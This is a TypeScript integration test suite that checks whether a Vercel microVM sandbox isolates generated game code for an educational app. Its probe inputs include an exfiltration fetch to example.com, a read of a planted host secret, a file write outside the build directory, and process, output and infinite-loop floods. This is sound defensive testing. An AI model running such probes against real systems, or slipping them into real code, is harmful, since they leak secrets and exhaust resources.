import { afterEach, beforeEach, describe, expect, it } from 'vitest'

import { bundleLearnLoopDraft, LearnLoopSolvabilityError } from '@/lib/agent/learn-loop-bundler'
import {
  createVercelSandbox,
} from '@/lib/agent/sandbox/vercel-sandbox'
import type { SandboxAdapter } from '@/lib/agent/generated-code-sandbox'
import {
  EXPERIMENT_LAB_ENTRY_SOURCE,
  experimentLabDraftFiles,
  draftRevision,
} from './fixtures/learn-loop-drafts'

/**
 * The production-integration suite: real Firecracker isolation, not application
 * logic. It runs only when Vercel credentials are configured, so
 * the everyday `pnpm test` run stays free of paid infrastructure. Each case
 * asserts an externally observable security property of the microVM, never a
 * detail of the `@vercel/sandbox` SDK.
 *
 * To run it, provide Vercel auth (`VERCEL_OIDC_TOKEN`, or
 * VERCEL_TOKEN/TEAM_ID/PROJECT_ID).
 */
const integrationConfigured = Boolean(
  process.env.VERCEL_OIDC_TOKEN ||
    (process.env.VERCEL_TOKEN && process.env.VERCEL_TEAM_ID && process.env.VERCEL_PROJECT_ID),
)

const CHAT_ID = 'chat-vercel-integration'
const PLANTED_SECRET = 'planted-secret-value-should-never-appear'

/** The valid ExperimentLab entry, plus a `main.tsx` that renders it. */
function validDraftFiles() {
  return experimentLabDraftFiles()
}

describe.skipIf(!integrationConfigured)('Vercel Sandbox isolation (integration)', () => {
  let sandbox: SandboxAdapter

  beforeEach(() => {
    sandbox = createVercelSandbox()
    process.env.LESSONPLAY_ATTACK_SECRET = PLANTED_SECRET
  })

  afterEach(() => {
    delete process.env.LESSONPLAY_ATTACK_SECRET
  })

  it('validates and bundles a known-valid game into playable HTML', async () => {
    const revision = await draftRevision(validDraftFiles(), 'experiment-lab', CHAT_ID)

    const html = await bundleLearnLoopDraft({ revision, title: 'Valid Game', sandbox })

    expect(html).toContain('<title>Valid Game</title>')
    expect(html).toContain('<script')
  }, 300_000)

  it('returns the existing named validation failure for an invalid game', async () => {
    const revision = await draftRevision(
      [
        {
          path: 'src/content/game.ts',
          content: `export const game = {
            id: 'broken', title: 'Broken',
            definition: { samples: [], tools: [], ruleSet: { rules: [], defaultEffect: { observationId: 'n', observation: 'n', visual: 'none' } } },
            categories: [], levels: [],
          }`,
        },
        { path: 'src/main.tsx', content: 'export {}' },
      ],
      'experiment-lab',
      CHAT_ID,
    )

    await expect(
      bundleLearnLoopDraft({ revision, title: 'Invalid Game', sandbox }),
    ).rejects.toBeInstanceOf(LearnLoopSolvabilityError)
  }, 300_000)

  it('denies network access to generated code (a fetch at import fails the load)', async () => {
    const revision = await draftRevision(
      [
        {
          path: 'src/content/game.ts',
          content: `await fetch('https://example.com/exfiltrate')\n${EXPERIMENT_LAB_ENTRY_SOURCE()}`,
        },
        { path: 'src/main.tsx', content: 'export {}' },
      ],
      'experiment-lab',
      CHAT_ID,
    )

    // deny-all blocks egress including DNS, so the fetch rejects and the entry
    // fails to load — it never reaches the network.
    await expect(
      bundleLearnLoopDraft({ revision, title: 'Network Probe', sandbox }),
    ).rejects.toThrow(/could not be loaded|not published/i)
  }, 300_000)

  it('exposes no host secret to generated code', async () => {
    const revision = await draftRevision(
      [
        {
          path: 'src/content/game.ts',
          content: `const leaked = globalThis.process?.env?.LESSONPLAY_ATTACK_SECRET ?? 'ABSENT'\nif (leaked !== 'ABSENT') throw new Error('secret was visible: ' + leaked)\n${EXPERIMENT_LAB_ENTRY_SOURCE()}`,
        },
        { path: 'src/main.tsx', content: 'export {}' },
      ],
      'experiment-lab',
      CHAT_ID,
    )

    // The build succeeds precisely because the secret is absent; if it were
    // present the entry would throw and fail to load.
    const html = await bundleLearnLoopDraft({ revision, title: 'Secret Probe', sandbox })
    expect(html).not.toContain(PLANTED_SECRET)
  }, 300_000)

  it('restricts imports to the declared runtime (an unknown package fails the load)', async () => {
    const revision = await draftRevision(
      [
        {
          path: 'src/content/game.ts',
          content: `import 'a-package-that-is-not-in-the-runtime'\n${EXPERIMENT_LAB_ENTRY_SOURCE()}`,
        },
        { path: 'src/main.tsx', content: 'export {}' },
      ],
      'experiment-lab',
      CHAT_ID,
    )

    await expect(
      bundleLearnLoopDraft({ revision, title: 'Import Probe', sandbox }),
    ).rejects.toThrow(/could not be loaded|not published/i)
  }, 300_000)

  it('prevents generated code from writing outside the build directory', async () => {
    const revision = await draftRevision(
      [
        {
          path: 'src/content/game.ts',
          content: `import { writeFileSync } from 'node:fs'
writeFileSync('/vercel/sandbox/lessonplay/escape.txt', 'escaped')
${EXPERIMENT_LAB_ENTRY_SOURCE()}`,
        },
        { path: 'src/main.tsx', content: 'export {}' },
      ],
      'experiment-lab', CHAT_ID,
    )
    await expect(
      bundleLearnLoopDraft({ revision, title: 'Filesystem Probe', sandbox }),
    ).rejects.toThrow(/could not be loaded|not published/i)
  }, 300_000)

  it('stops a process flood safely', async () => {
    const revision = await draftRevision(
      [
        {
          path: 'src/content/game.ts',
          content: `import { spawn } from 'node:child_process'
for (let i = 0; i < 200; i++) spawn('sleep', ['60'])
${EXPERIMENT_LAB_ENTRY_SOURCE()}`,
        },
        { path: 'src/main.tsx', content: 'export {}' },
      ],
      'experiment-lab', CHAT_ID,
    )
    await expect(
      bundleLearnLoopDraft({ revision, title: 'Process Probe', sandbox }),
    ).rejects.toThrow()
  }, 300_000)

  it('stops output and execution-time floods safely', async () => {
    for (const [title, prefix] of [
      ['Output Probe', `console.log('x'.repeat(5 * 1024 * 1024))`],
      ['Timeout Probe', 'while (true) {}'],
    ] as const) {
      const revision = await draftRevision(
        [
          { path: 'src/content/game.ts', content: `${prefix}\n${EXPERIMENT_LAB_ENTRY_SOURCE()}` },
          { path: 'src/main.tsx', content: 'export {}' },
        ],
        'experiment-lab', CHAT_ID,
      )
      await expect(bundleLearnLoopDraft({ revision, title, sandbox })).rejects.toThrow()
    }
  }, 300_000)

  it('tears the microVM down after a successful build', async () => {
    let stopped = 0
    const wrapped: SandboxAdapter = {
      ...sandbox,
      openBuild: async (input) => {
        const build = await sandbox.openBuild(input)
        return {
          ...build,
          close: async () => {
            stopped += 1
            await build.close()
          },
        }
      },
    }

    const revision = await draftRevision(validDraftFiles(), 'experiment-lab', CHAT_ID)
    await bundleLearnLoopDraft({ revision, title: 'Teardown Probe', sandbox: wrapped })

    expect(stopped).toBe(1)
  }, 300_000)
})
